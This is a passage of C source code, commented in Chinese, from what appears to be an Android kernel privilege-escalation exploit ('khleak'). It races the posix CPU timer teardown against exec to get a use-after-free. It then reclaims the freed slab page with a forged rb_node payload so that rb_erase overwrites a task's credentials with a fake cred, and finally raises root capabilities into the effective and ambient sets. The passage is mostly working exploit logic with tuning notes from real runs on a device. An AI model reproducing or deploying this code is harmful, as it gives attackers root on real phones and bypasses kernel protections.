	 * 载体写入长度必须正好等于一页 slab（order-1 = 8KB）。
	 * 写小了只会拿到 order-0 的 4KB 块，永远顶不掉 8KB 的 slab 页；
	 * 写大了会去要 order-2，反而与 victim 页不同一个 order。
	 * 这两个值现在都是常量；一旦有人只改了 slab order 而忘了改载体，
	 * 这里会立刻报出来，而不是“抢不到页”地退化成低命中率。
	 */
	if ((uint32_t)XR_STREAM_LEN != MIRO_KITIMER_SLAB_SIZE)
		ERR("[stream] 载体长度 %d 与 slab %u 不符（很可能抢不到整页）",
		    XR_STREAM_LEN, MIRO_KITIMER_SLAB_SIZE);

	LOG("[stream] pairs=%d base=0x%" PRIx64 " off=0x%x len=%d cpus=%d",
	    g_nstream, base, node_off, XR_STREAM_LEN, ncpu);

	(void)buffer_set_kb(4096);
	/*
	 * 【顺序完全照抄 xring xr_reclaim_stream】
	 *
	 *  1. 注册 enable_event（写到 rss_stat/trigger）
	 *  2. trace_off_on()：清缓冲并重新打开 tracing
	 *  3. kick_rss()：【清完才踢】，让 rss_stat 事件真实发生，
	 *     从而执行挂在上面的 enable_event → 目标事件真正开启
	 *
	 * 【之前的错误】用 ev_arm() 时顺序是
	 *   触发 enable_event -> tracing_on -> rss_enable -> kick ×2
	 * 然后外面再调 trace_off_on() 清缓冲。
	 * 结果：kick 产生的记录被清掉，而且清掉之后再没有 kick，
	 * enable_event 触发器从未被执行 → 事件实际没开。
	 * 实测就是 del=0 / ei=0 / mm_page_free 永远看不到。
	 */
	(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kmem:mm_page_alloc\n");
	(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kmem:mm_page_free\n");
	(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:del\n");
	(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:pe\n");
	(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:ei\n");
	/*
	 * rs / tk / ems / emr 都是重负载探针，只在 --diag 时开。
	 *
	 * 【曾踩过的坑】rs 只在 plant_arm_probes() 里创建了 kprobe、
	 * 却漏了这里的 enable_event，于是 rs 永远是 0；而我拿 “rs=0”
	 * 当 “锁是空的” 去下结论——那是错的。
	 */
	if (g_diag) {
		(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:rs\n");
		(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:tk\n");
		(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:ems\n");
		(void)tr_write(MIRO_EV_TRIGGER, "enable_event:kd:emr\n");
	}
	/*
	 * 【不清缓冲】只打开 tracing。
	 *
	 * do_exit 里的 exit_itimers / posix_cpu_timer_del 很可能就发生在
	 * 接下来的 page_freed 等待期间（尤其 status=0 时 exec 成功、
	 * 新映像立刻 _exit(0)）。若在这里清缓冲，那些记录全被抹掉——
	 * 实测上一轮 del=0 / ei=0，只剩下 waitpid 时才发生的 pe=1。
	 *
	 * 每次 attempt 的 victim pfn 都不同，整缓冲区搜 pfn 不会串轮。
	 */
	(void)tracing_set(1);
	kick_rss(16);	/* rss_stat 真正发生，才会执行上面注册的 enable_event */

	{
		struct timespec pause = { .tv_nsec = 200000000 };
		int freed = 0;

		/*
		 * 优先认 order=1 的 free。
		 * 同一 pfn 上的 order-0 free（只释放半页）不代表整块
		 * order-1 已经回到 buddy，拿它当信号会提前开写。
		 */
		for (int i = 0; i < 40 && !freed; i++) {
			nanosleep(&pause, NULL);
			freed = trace_seen_order_line("mm_page_free:", base,
						      "order=1", -1, freeline,
						      sizeof(freeline));
		}
		/*
		 * 兜底：8 秒都没等到 order=1 的 free 记录时，退回旧判据（只看 pfn）。
		 *
		 * 两种情况会走到这里：
		 *   a. mm_page_free 打印的 order 不是 1（块已经被拆过）；
		 *   b. 载体本身就是 order=2（8192 字节 + skb_shared_info 进 kmalloc-16k）。
		 * 不能因为格式/尺寸差异把整轮白白丢掉。
		 * 这一步只影响“什么时候开始写”，不影响命中归属：
		 * 命中仍按 pid + order 校验，认领不了别人的页。
		 */
		if (!freed) {
			freed = trace_seen_order_line("mm_page_free:", base, NULL, -1,
						      freeline, sizeof(freeline));
			if (freed)
				LOG("[stream] 未见 order=1 的 free，退回按 pfn 判定");
		}
		free_cpu = freed ? line_cpu(freeline) : -1;
		LOG("[stream] page_freed=%d free_cpu=%d", freed, free_cpu);
		if (freed)
			LOG("[stream] free 行: %.200s", freeline);
	}

	/*
	 * 写入：6 轮 × 80 次。
	 *
	 * 第一轮先 pin 到 page_free 所在核（页就在那颗核的 pcplist 上），
	 * 之后按 i % ncpu 轮转；free_cpu 未知时直接走轮转。
	 * O_NONBLOCK + 16MB 缓冲保证不会阻塞；写满就换下一个 socket。
	 */
	clock_gettime(CLOCK_MONOTONIC, &start);
	for (int round = 0; round < g_write_rounds && !hit; round++) {
		int sock = 0;

		for (int i = 0; i < g_writes_per_round && !hit; i++) {
			ssize_t n;

			if (round == 0 && free_cpu >= 0)
				(void)pin_cpu(free_cpu);
			else
				(void)pin_cpu(i % ncpu);
			n = write(g_stream[sock][0], pat, XR_STREAM_LEN);
			if (n == XR_STREAM_LEN)
				writes++;
			else if (++sock >= g_nstream)
				break;
		}
		/*
		 * 命中判据（三层，缺一不可）：
		 *   a. pfn 精确等于 base（已有的判据）
		 *   b. 该行的 pid == getpid()  —— 必须是我们自己分配的
		 *   c. order != 0              —— 不能是 4KB 子分配
		 *
		 * 【b 为什么必须】pfn 相同只证明“这一页刚被分配”，不证明是
		 * 我们分配的。下游 piano 上目标 pfn 被 RenderThread /
		 * MB.GLThread 以 order-0 抢走，我们照样认领 →
		 * rb_erase 拿别人的页内容做旋转 → panic（连爆两次）。
		 * 注意不能用 comm 判断：socket 写发生在【主进程】，comm 不携带
		 * 归属信息，pid 才是可以直接对比的数值。
		 *
		 * 【c 为什么必须】我们自己的一次 write 也可能顺带产生 order-0
		 * 子分配（skb 头等）。order-0 那半页里没有铺我们的 8192 字节，
		 * 认领它同样会让 rb_erase 读到垃圾。
		 *
		 * 【不写死 order=1】载体分配到底落在 order 1 还是 2，取决于
		 * kmalloc-8k/16k 与 skb_shared_info 的开销，各内核不一定一样；
		 * 只要 order>=1，我们的 payload 就从块首开始铺满前一页。
		 */
		hit = trace_seen_order_line("mm_page_alloc:", base, NULL,
					    me, hitline, sizeof(hitline));
		if (hit) {
			int ord = line_order(hitline);

			if (ord == 0) {
				LOG("[stream] 命中行是 order=0 子分配（没有 8KB payload），丢弃: %.160s",
				    hitline);
				hit = 0;
			} else if (ord < 0) {
				/*
				 * 行里没有 order 字段：无法确认这页是不是载体。
				 * 宁可丢掉，也不能拿“看不出来”当“是我的”。
				 * 真实行会由下面的 MISS 诊断原样打出来。
				 */
				LOG("[stream] 命中行没有 order 字段，无法确认载体，丢弃: %.160s",
				    hitline);
				hit = 0;
			}
		}
		clock_gettime(CLOCK_MONOTONIC, &now);
		if (now.tv_sec - start.tv_sec > 8)
			break;
	}

	(void)tracing_set(0);
	if (hit) {
		LOG("[stream] HIT pfn=0x%" PRIx64, base);
		LOG("[stream] 命中行: %.200s", hitline);
	} else {
		/*
		 * 诊断：这一页到底被谁拿走了？
		 * 只按 pfn 再查一遍（不管 pid/order）。查到就说明确实有人分配了
		 * 这一页但不是我们 —— 那就是别人的页，绝不能认领。
		 */
		char alien[512] = { 0 };

		if (trace_seen_order_line("mm_page_alloc:", base, NULL, -1,
					  alien, sizeof(alien)))
			LOG("[stream] MISS —— pfn 已被他人/其他 order 占走: %.200s",
			    alien);
		else
			LOG("[stream] MISS pfn=0x%" PRIx64 "（无人分配）", base);
	}
	LOG("[stream] writes=%d hit=%d", writes, hit);

	munmap(pat, 8192);
	if (!hit)
		stream_close();
	/* 命中后保持 socket 打开：页必须一直被我们持有 */
	return hit ? 0 : -1;
}

/* ------------------------------------------------------------------ 回收安全门 */

/*
 * 判断子进程是【被我们 SIGKILL 掉的】还是【exec 失败后自己死掉的】。
 *
 * 【为什么这是安全门】
 * 窗口打开（exec_mmap 返回 -EINTR）时，子进程在 begin_new_exec() 的
 * posix_cpu_timers_exit() 之前就 do_exit()，exit_itimers() 已经把
 * k_itimer 释放，而节点仍挂在 rbtree 上。
 * 一旦这个状态被 release_task() 走过（= 我们 waitpid 回收僵尸），
 * timerqueue_del -> rb_erase(stale node) 就会把一块【别人的】空闲页
 * 当 rb_left/rb_right 读出来做旋转并写回。
 *
 * 判据（与代码里本来就用的成功判据同源）：
 *   CLD_KILLED + SIGKILL -> 它当时还活着，没走“失败的 exec”
 *                           -> 回收安全
 *   CLD_EXITED / DUMPED  -> 窗口已打开 -> 绝不能回收
 *
 * 返回：1 = 可安全回收，0 = 危险，-1 = 等不到结论（按危险处理）。
 *
 * 复用 race_wait_zombie()：它就是 WNOWAIT 等待，不回收僵尸，返回 si_code。
 */
static int child_reap_is_safe(pid_t child, int *how_out)
{
	/*
	 * 【变量名不能叫 si_status】glibc/bionic 的 <siginfo.h> 把它定义成
	 * 宏（_sifields._sigchld._status），声明局部变量会直接报
	 * “expected ';' at end of declaration”。同理不能用 si_code。
	 */
	int how_status = 0;
	int code = race_wait_zombie(child, &how_status);

	if (how_out)
		*how_out = code;
	if (code == KH_CLD_KILLED && how_status == SIGKILL)
		return 1;
	if (code <= 0)		/* waitid 失败 / 20s 内没变成僵尸 */
		return -1;
	return 0;
}

/*
 * 【fail-closed】窗口已打开但没抢到页：绝不回收僵尸。
 *
 * 回收 = release_task -> posix_cpu_timers_exit -> rb_erase(stale node)，
 * 而页不是我们的。没有任何用户态办法能安全撤销这个状态，
 * 唯一干净的解法是【硬重启】（重启不走 release_task）。
 *
 * 所以这里挂住不动：
 *   - 不 waitpid（回收即触发写）
 *   - 不退出（退出后僵尸被 init 收养并回收，同样触发写）
 *   - 忽略 SIGINT/SIGTERM/SIGHUP（防 Ctrl-C 或 adb 断开把进程打死）
 *
 * 后果是留下一个挂住的进程，但那是唯一安全的状态；重启后一切清空。
 */
static void plant_park_fail_closed(pid_t child)
{
	(void)alarm(0);
	(void)signal(SIGINT, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGQUIT, SIG_IGN);
	(void)signal(SIGALRM, SIG_IGN);

	/*
	 * 【必须改名】clean 的 ④ 会按 comm 匹配 "khleak" 并 SIGKILL 它。
	 * 杀掉本进程 = 僵尸交给 init 回收 = 触发那次写。
	 * "khleak-park" 不以 "khl-" 开头、也不等于 "khleak"，
	 * 因此 clean 会跳过它（并在 ps 里一眼能看出来该重启）。
	 */
	(void)prctl(PR_SET_NAME, "khleak-park", 0, 0, 0);

	ERR("");
	ERR("###############################################################");
	ERR("#  【已停止】抢页失败，而漏洞窗口已经打开                      #");
	ERR("###############################################################");
	ERR("  子进程 pid=%d 处于“timer 已 free、节点仍在树上”的状态。",
	    (int)child);
	ERR("  此时回收僵尸会让 rb_erase 把【别人的空闲页】当 rbtree 做旋转写回，");
	ERR("  后果是 kernel panic / 立即重启。");
	ERR("");
	ERR("  本进程会一直挂在这里：不回收、不退出。请做到：");
	ERR("    1. 【不要 kill 它】—— kill 之后僵尸会被 init 回收，一样会炸");
	ERR("    2. 不要 Ctrl-C / 不要断 adb（这四类信号已忽略）");
	ERR("    3. 【硬重启手机】，重启后一切清空");
	ERR("");
	ERR("  本进程 comm 已改为 khleak-park，clean 不会去杀它。");
	ERR("  重启后建议先跑一次：su -c \"/data/local/tmp/khleak clean\"");
	ERR("###############################################################");

	for (;;) {
		sleep(300);
		ERR("[park] 仍在等硬重启（pid=%d 的僵尸保持未回收）",
		    (int)child);
	}
}

/* ------------------------------------------------------------------ 一轮 UAF */

/* 前向声明：holder 唤醒（定义在文件后半的 holder 段） */
static void one_uaf_notify_holder(void);

/* 前向声明（实现位于文件末尾的计数诊断段） */
static int count_kprobe_hits(const char *tag);
static int count_del_head_nonzero(void);

/*
 * plant 路径也装 del/pe/ei 探针。
 *
 * 【为什么必须在这里装】
 * comm 不变有两种完全不同的原因，必须分开：
 *   A. release_task 时 victim 节点仍在树上，但页内容不是我们的
 *      => 应看到 del(head!=0) > 0
 *   B. exec_mmap 成功，0x506c 已把树清空
 *      => del(head!=0) == 0
 * 之前只有 status=9 一个信号，它无法区分两者。
 */
static void plant_arm_probes(void)
{
	(void)kprobe_del("kd", "del");
	(void)kprobe_del("kd", "pe");
	(void)kprobe_del("kd", "ei");
	(void)kprobe_del("kd", "rs");
	/*
	 * del 探针读的是 k_itimer 里 node 之后的 head 指针。
	 * 写死 +0x98 等于把 node=0x78 也写死了 —— 换成从 profile 推。
	 */
	{
		char spec[128];

		snprintf(spec, sizeof(spec),
			 "posix_cpu_timer_del head=+0x%x(%%x0):x64",
			 MIRO_KITIMER_HEAD);
		if (kprobe_add("kd", "del", spec, false))
			ERR("kprobe del 失败");
	}
	if (kprobe_add("kd", "pe", "posix_cpu_timers_exit", false))
		ERR("kprobe pe 失败");
	if (kprobe_add("kd", "ei", "exit_itimers", false))
		ERR("kprobe ei 失败");
	/*
	 * rwsem 慢路径计数。
	 *
	 * down_write_killable 的快路径是纯 CAS，不检查信号；
	 * 只有进慢路径（锁被别人持着）才会看 signal_pending 并返回 -EINTR。
	 * 所以这个计数能直接分辨：
	 *   rs > 0 但 ret=0  -> 进了慢路径但 SIGKILL 还没挂起（killer 太晚）
	 *   rs == 0          -> 锁是空的，exec_mmap 走快路径（locker 没盯住）
	 */
	/*
	 * ★ 重负载诊断探针——【默认全部关闭】。
	 *
	 * rwsem_down_write_slowpath / exec_mmap 都是全系统最热的路径。
	 * 每个断点都要陷入内核、且 handler 在关中断下跑，会明显拖慢
	 * 整机调度。实测：挂了 rs 之后成功率从 ~50% 直接掉到 0。
	 *
	 * 只在排查时用 --diag 打开。
	 */
	if (!g_diag)
		return;

	if (kprobe_add("kd", "rs", "rwsem_down_write_slowpath", false))
		ERR("kprobe rs 失败");
	if (kprobe_add("kd", "tk",
		       "__arm64_sys_tgkill sig=%x2:s32", false))
		ERR("kprobe tgkill 失败");
	if (kprobe_add("kd", "ems", "exec_mmap", false))
		ERR("kprobe exec_mmap 失败");
	if (kprobe_add("kd", "emr", "exec_mmap ret=$retval:s64", true))
		ERR("kretprobe exec_mmap 失败");
}

/* 返回本轮窗口是否打开（del 入口有 head!=0 的记录） */
static int plant_window_open(void)
{
	return count_del_head_nonzero() > 0;
}

static void plant_report_probes(void)
{
	int ndel = count_kprobe_hits("del:");
	int nhead = count_del_head_nonzero();
	int npe = count_kprobe_hits("pe:");
	int nei = count_kprobe_hits("ei:");
	int nrs = g_diag ? count_kprobe_hits("rs:") : -1;
	/*
	 * 本轮到底有没有探针数据。
	 * ei = exit_itimers，任何任务退出都会走一次；它若为 0，说明这些
	 * 探针根本没 arm 过，下面的 0 全是“没测”，不是“没发生”。
	 */
	int probe_data = ndel > 0 || npe > 0 || nei > 0;

	if (g_diag)
		LOG("[uaf] del=%d  del(head!=0)=%d  pe=%d  ei=%d  rs=%d",
		    ndel, nhead, npe, nei, nrs);
	else
		LOG("[uaf] del=%d  del(head!=0)=%d  pe=%d  ei=%d", ndel,
		    nhead, npe, nei);

	g_win_open = (nhead > 0);
	if (nhead > 0)
		LOG("[uaf] => 窗口【已打开】：节点在 release_task 时仍在树上");
	else if (!probe_data)
		/*
		 * 【零不等于“没发生”——这条以前是错的】
		 * root 路径只注册探针、不 arm（见 plant_arm_probes），
		 * 所以 del/pe/ei 恒为 0。旧代码把 0 读成“窗口未开”，
		 * 于是【每一轮成功的日志都在说窗口未开】——而成功恰恰
		 * 是因为窗口开了、节点留在树上、rb_erase 才写到了我们的页。
		 * 判定“能不能回收”用的就是这个 0，所以必须说清楚。
		 */
		LOG("[uaf] => kd/* 本轮未 arm（root 路径只注册不 arm），"
		    "以上计数恒为 0，【不能】据此判断窗口；要看窗口用 delcount");
	else if (nrs > 0)
		LOG("[uaf] => 窗口未开，但 exec_mmap 进了慢路径（rs=%d）："
		    "SIGKILL 还没挂起", nrs);
	else if (nrs == 0)
		LOG("[uaf] => 窗口未开，且 rs=0：那一刻 mmap_lock 是空的");
	else
		/*
		 * 【不要在没有 rs 探针时下结论】
		 * rs 默认不开（它会拖慢时序）。此时 rs 恒为 0，
		 * 拿它当“锁是空的”证据是错的——这就是之前误判的来源。
		 */
		LOG("[uaf] => 窗口未开。未开 rs 探针，无法区分原因；"
		    "排查时加 --diag");
	(void)kprobe_del("kd", "del");
	(void)kprobe_del("kd", "pe");
	(void)kprobe_del("kd", "ei");
	(void)kprobe_del("kd", "rs");
	(void)kprobe_del("kd", "tk");
	(void)kprobe_del("kd", "ems");
	(void)kprobe_del("kd", "emr");
}

/*
 * 完整一轮：
 *   fork -> 子进程铺 VMA/起 helper/起 exec 线程 -> 建 2048 timer
 *   -> 取 victim -> 放行 execve -> 抢页铺模式
 *   -> waitid(WNOWAIT) 确认僵尸 -> waitpid 触发 release_task -> rb_erase
 */
static int one_uaf(uint64_t target, int plant_cred)
{
	struct timespec c0, c1;
	long cms;
	pid_t child;
	int code, status = 0;
	int nptr = 0;
	uint64_t victim = 0;

	clock_gettime(CLOCK_MONOTONIC, &c0);
	race_reset();

	/*
	 * ###############################################################
	 * #  硬保护：上一轮的 helper 没死干净，就【不能再开新一轮】     #
	 * #                                                             #
	 * #  原因：locker 正在做 120MB mprotect 时，SIGKILL 只是挂起， #
	 * #  要等这次 mprotect 结束才真正退出（可达几百 ms）。若不等干净 #
	 * #  就开下一轮，每轮再叠 3 个，attempts=24 就能叠到十几个同时  #
	 * #  跑 120MB mprotect → watchdog → 整机死机。                    #
	 * #                                                             #
	 * #  这是实测证实过的死机手段（attempts=3 能跑，24 必死）。      #
	 * ###############################################################
	 */
	{
		int alive = race_sweep_helpers();

		if (alive > 0) {
			ERR("[guard] 还有 %d 个旧 helper 在跑 mprotect，"
			    "本轮跳过（不叠加负载）", alive);
			return -1;
		}
	}

	child = fork();
	if (child < 0)
		return -1;
	if (child == 0) {
		race_child();
		_exit(113);
	}

	if (race_wait_phase(1)) {
		ERR("[uaf] 子进程未就绪");
		kill(child, SIGKILL);
		race_stop_helpers();
		(void)waitpid(child, NULL, 0);
		return -1;
	}

	if (buffer_set_kb(4096) || ev_arm("kmem", "kmem_cache_alloc") ||
	    trace_off_on()) {
		kill(child, SIGKILL);
		race_stop_helpers();
		(void)waitpid(child, NULL, 0);
		return -1;
	}

	race_set_phase(2);
	if (race_wait_phase(3)) {
		ERR("[uaf] timer 没建起来");
		(void)tracing_set(0);
		kill(child, SIGKILL);
		race_stop_helpers();
		(void)waitpid(child, NULL, 0);
		return -1;
	}

	(void)tracing_set(0);
	if (collect_nth(race_victim_index(), &nptr, &victim)) {
		kill(child, SIGKILL);
		race_stop_helpers();
		(void)waitpid(child, NULL, 0);
		return -1;
	}
	if (nptr < race_ntimers() * 3 / 4) {
		ERR("[uaf] timer 太少 (%d, 期望 %d)", nptr, race_ntimers());
		kill(child, SIGKILL);
		race_stop_helpers();
		(void)waitpid(child, NULL, 0);
		return -1;
	}

	(void)ev_disarm("kmem", "kmem_cache_alloc");

	if (plant_cred)
		g_cred_kva = victim + MIRO_KITIMER_NODE;

	/*
	 * 照抄 xring：放行 execve 后再 arm mm_page_alloc/free，
	 * 由 reclaim_stream 内部完成（它会先建 socket，再 arm，再等 page_freed）。
	 * 旧实现在这里就 arm 并清了一次 trace，随后 reclaim_stream 又清一次，
	 * 可能把已产生的 mm_page_free 记录抹掉。
	 */
	/*
	 * 只注册探针（不 arm）。arm 放在 reclaim_stream 内部、trace_off_on 之后，
	 * 否则 ev_arm 的 kick_rss 产生的记录会被随后的清缓冲抹掉。
	 */
	plant_arm_probes();
	race_set_phase(4);	/* 放行 execve */

	if (reclaim_stream(victim, target, plant_cred)) {
		clock_gettime(CLOCK_MONOTONIC, &c1);
		cms = (c1.tv_sec - c0.tv_sec) * 1000 +
		      (c1.tv_nsec - c0.tv_nsec) / 1000000;
		LOG("[cycle] ms=%ld result=page_miss", cms);
		race_stop_helpers();

		/*
		 * 【安全门】抢页失败后，能不能回收僵尸取决于窗口有没有打开。
		 *
		 * 旧代码无条件 kill + waitpid 回收，用一行 diag 去换
		 * 一次不可恢复的内核写：窗口已打开时，release_task ->
		 * rb_erase(stale node) 会把别人的空闲页当 rbtree 旋转写回。
		 *
		 * 现在：先 kill（幂等；窗口已开时它本来就在退出），
		 * 再用 waitid(WNOWAIT) 【不回收】地看它到底怎么死的：
		 *   被 SIGKILL 收掉  -> 窗口没开 -> 回收安全，可以继续下一轮
		 *   EXITED / DUMPED -> 窗口已开 -> 停车，绝不回收
		 */
		kill(child, SIGKILL);
		{
			int how = -1;
			int safe = child_reap_is_safe(child, &how);

			/* 先留证据再决定：下面可能再也打印不了了 */
			(void)tracing_set(0);
			plant_report_probes();
			race_dump_locker_timings();

			LOG("[guard] 子进程死因：si_code=%d（%s）", how,
			    how == KH_CLD_EXITED ? "EXITED" :
			    how == KH_CLD_KILLED ? "KILLED" :
			    how == KH_CLD_DUMPED ? "DUMPED" : "未知");

			/*
			 * 两道判据，任一指向“危险”就停车：
			 *   ① si_code 不是 KILLED+SIGKILL （子进程不是被我们杀的）
			 *   ② del(head!=0) > 0           （我们自己的 del 入口看到节点还在树上）
			 *
			 * 【①②的数据可得性不一样，必须说清楚】
			 * ① 永远有数据：waitid 一定给出死因。
			 * ② 只有 del 探针被 arm 过才有记录。root 路径不 arm 它
			 *    （plant_arm_probes 只注册、不 enable），所以这里是 0/0 ——
			 *    那是“没数据”，不是“检查通过”。日志里把总记录数一起打出来
			 *    就是为了让这两件事分得开。
			 *
			 * 【②为什么留着】panic 的机理是“页不是我们的 + 节点还在树上”。
			 * ① 只看死因，看不出节点状态；一旦将来 arm 了 del，
			 * ② 就能独立抓住“被 SIGKILL 收掉但节点仍在树上”这个组合。
			 */
			if (safe != 1 || plant_window_open()) {
				int ndel = count_kprobe_hits("del:");

				ERR("[guard] si_code=%d（%s） del(head!=0)=%d，del 记录 %d 条",
				    how,
				    safe == 1 ? "被我们杀掉" :
				    safe == 0 ? "子进程自己死的" : "等不到结论",
				    count_del_head_nonzero(), ndel);
				if (safe != 1 && ndel == 0)
					ERR("[guard] 注：②无数据（del 探针本轮未 arm），"
					    "本次停车只依据①");
				ERR("[guard] —— 窗口已打开，不回收僵尸");
				plant_park_fail_closed(child);
			}
			LOG("[guard] 窗口未打开，回收后可重试");
		}
		(void)waitpid(child, NULL, 0);
		return -1;
	}

	/*
	 * 【不 清缓冲】直接保持 tracing 开着。
	 * del / pe / ei 可能发生在 reclaim_stream 期间或之后，
	 * 一律不能抹去。
	 */
	(void)tracing_set(1);

	code = race_wait_zombie(child, &status);
	LOG("[uaf] child=%d code=%d status=%d", child, code, status);
	if (waitpid(child, &status, 0) < 0)
		return -1;
	(void)tracing_set(0);
	plant_report_probes();
	race_dump_locker_timings();

	/*
	 * 【关键时机】reap 刚刚完成：release_task → posix_cpu_timers_exit
	 * → rb_erase 已经把 holder 的 task->cred 换成假 cred。
	 * 现在才唤醒 holder，让它去续期。
	 */
	if (plant_cred)
		one_uaf_notify_holder();

	clock_gettime(CLOCK_MONOTONIC, &c1);
	cms = (c1.tv_sec - c0.tv_sec) * 1000 +
	      (c1.tv_nsec - c0.tv_nsec) / 1000000;
	race_stop_helpers();
	LOG("[cycle] ms=%ld result=ok", cms);

	/* 参考实现的成功判据：僵尸必须是被 SIGKILL 收掉的 */
	if (!WIFSIGNALED(status) || WTERMSIG(status) != SIGKILL) {
		LOG("[uaf] 不是 SIGKILL（status=%d），本轮不算命中", status);
		/*
		 * 必须立即释放载体页。
		 * 若一直持有，那块带着伪造 rb_node 的 8KB 页会留在系统里，
		 * 后续任何一次 release_task 碰到它都可能写坏内存 —— 实测直接重启。
		 */
		reclaim_release();
		return -1;
	}
	return 0;
}

/* ------------------------------------------------------------------ 对外入口 */

static void read_comm(char *out, size_t cap)
{
	FILE *f;

	out[0] = '\0';
	f = fopen("/proc/self/comm", "r");
	if (!f)
		return;
	if (fgets(out, (int)cap, f)) {
		out[strcspn(out, "\r\n")] = '\0';
	}
	fclose(f);
}

/* 返回 -1 = 读失败，0 = Permissive，1 = Enforcing */
static int read_enforce_num(void)
{
	char buf[8] = { 0 };
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd < 0)
		return -1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	return buf[0] == '0' ? 0 : 1;
}

static void read_enforce(void)
{
	char buf[8] = { 0 };
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);

	if (fd < 0) {
		LOG("[selinux] enforce 读取失败 errno=%d", errno);
		return;
	}
	if (read(fd, buf, sizeof(buf) - 1) > 0)
		LOG("[selinux] enforce=%s", buf);
	close(fd);
}

/* 读 /proc/self/status 的 Uid: 行 → real / effective / saved / fs */
static void read_ids(unsigned *r, unsigned *e, unsigned *s, unsigned *f)
{
	FILE *fp = fopen("/proc/self/status", "r");
	char line[256];

	*r = *e = *s = *f = 0xffffffffu;
	if (!fp)
		return;
	while (fgets(line, sizeof(line), fp)) {
		if (strncmp(line, "Uid:", 4))
			continue;
		(void)sscanf(line + 4, "%u %u %u %u", r, e, s, f);
		break;
	}
	fclose(fp);
}

/* ------------------------------------------------------------------ caps */

/*
 * ###############################################################
 * #  为什么还需要处理 capabilities                              #
 * #                                                             #
 * #  实测现象（miro，fsuid 已全部归零）：                       #
 * #      uid=0 euid=0 suid=0 fsuid=0     ← cred 完全干净       #
 * #      id → uid=0(root) gid=0(root)    ← 看着就是 root       #
 * #      ls /data/local/tmp              ← Permission denied    #
 * #                                                             #
 * #  原因：/data/local/tmp 是 drwxrwx--x shell shell（0771）。  #
 * #  fsuid=0/gid=0 不匹配 owner/group，落在 others（只有 x）。  #
 * #  绕过 DAC 的唯一办法是 CAP_DAC_OVERRIDE，而它在              #
 * #  【effective】集合里。                                       #
 * #                                                             #
 * #  而 execve 的算法（capabilities(7)）：                       #
 * #      P'(permitted) = ... | (F(permitted) & P(bounding)) ... #
 * #      P'(effective) = F(effective) ? P'(permitted) : ambient #
 * #  /system/bin/sh 没有 file caps，所以：                        #
 * #      permitted = bounding（满的）                          #
 * #      effective = 0（空的）                                  #
 * #  这就是“uid 是 root 但 ls 不行”的根因。                     #
 * #                                                             #
 * #  修法：                                                      #
 * #   1. exec 自己（拿到 permitted=bounding）                  #
 * #   2. capset 把 effective = permitted（允许，因为           #
 * #      permitted 未变，只需 effective ⊆ permitted）          #
 * #   3. PR_CAP_AMBIENT_RAISE 把 caps 提到 ambient           #
 * #      （否则下一次 execve 又会把 effective 抹成 0）          #
 * #   4. 最后 execve 目标程序，ambient 让它带上 caps           #
 * ###############################################################
 */

#ifndef SYS_capget
#define SYS_capget 90
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif
#ifndef PR_CAP_AMBIENT
#define PR_CAP_AMBIENT 47
#endif
#ifndef PR_CAP_AMBIENT_RAISE
#define PR_CAP_AMBIENT_RAISE 2
#endif

/* 打印 CapInh/Prm/Eff/Bnd/Amb，定位“哪一层是空的” */
static void dump_caps(const char *tag)
{
	FILE *fp = fopen("/proc/self/status", "r");
	char line[256];
	char inh[32] = "?", prm[32] = "?", eff[32] = "?", bnd[32] = "?",
	     amb[32] = "?";

	if (!fp) {
		LOG("[caps:%s] /proc/self/status 不可读", tag);
		return;
	}
	while (fgets(line, sizeof(line), fp)) {
		if (!strncmp(line, "CapInh:", 7))
			sscanf(line + 7, "%31s", inh);
		else if (!strncmp(line, "CapPrm:", 7))
			sscanf(line + 7, "%31s", prm);
		else if (!strncmp(line, "CapEff:", 7))
			sscanf(line + 7, "%31s", eff);
		else if (!strncmp(line, "CapBnd:", 7))
			sscanf(line + 7, "%31s", bnd);
		else if (!strncmp(line, "CapAmb:", 7))
			sscanf(line + 7, "%31s", amb);
	}
	fclose(fp);

	LOG("[caps:%s] Inh=%s Prm=%s Eff=%s Bnd=%s Amb=%s", tag, inh, prm,
	    eff, bnd, amb);
}

/*
 * 把 effective + ambient 顶起来。返回 0 = 至少让 effective 非空。
 */
static int raise_caps(void)
{
	struct kh_cap_hdr hdr;
	struct kh_cap_data dat[2];
	int i, raised_amb = 0;
	uint64_t permitted = 0, effective = 0;

	memset(&hdr, 0, sizeof(hdr));
	memset(dat, 0, sizeof(dat));
	hdr.version = KH_CAP_VERSION_3;
	hdr.pid = 0;

	if (syscall(SYS_capget, &hdr, dat) != 0) {
		ERR("[caps] capget 失败 errno=%d", errno);
		return -1;
	}
	permitted = ((uint64_t)dat[1].permitted << 32) | dat[0].permitted;
	effective = ((uint64_t)dat[1].effective << 32) | dat[0].effective;

	if (permitted == 0) {
		ERR("[caps] permitted 为空：exec 没把 bounding 带回来");
		ERR("[caps] 说明 CapBnd 里没有需要的 cap，后续 ls/insmod 会被拒");
		return -1;
	}

	/* 1) effective = permitted，inheritable = permitted */
	dat[0].permitted = (uint32_t)permitted;
	dat[1].permitted = (uint32_t)(permitted >> 32);
	dat[0].effective = (uint32_t)permitted;
	dat[1].effective = (uint32_t)(permitted >> 32);
	dat[0].inheritable = (uint32_t)permitted;
	dat[1].inheritable = (uint32_t)(permitted >> 32);

	if (syscall(SYS_capset, &hdr, dat) != 0)
		ERR("[caps] capset(eff=perm=inh) 失败 errno=%d", errno);

	/* 2) 提到 ambient，这样下一次 execve 不会把 effective 又抹掉 */
	for (i = 0; i < 64; i++) {
		if (!(permitted & (UINT64_C(1) << i)))
			continue;
		if (syscall(SYS_prctl, PR_CAP_AMBIENT,
			    PR_CAP_AMBIENT_RAISE, i, 0, 0) == 0)
			raised_amb++;
	}

	effective = 0;
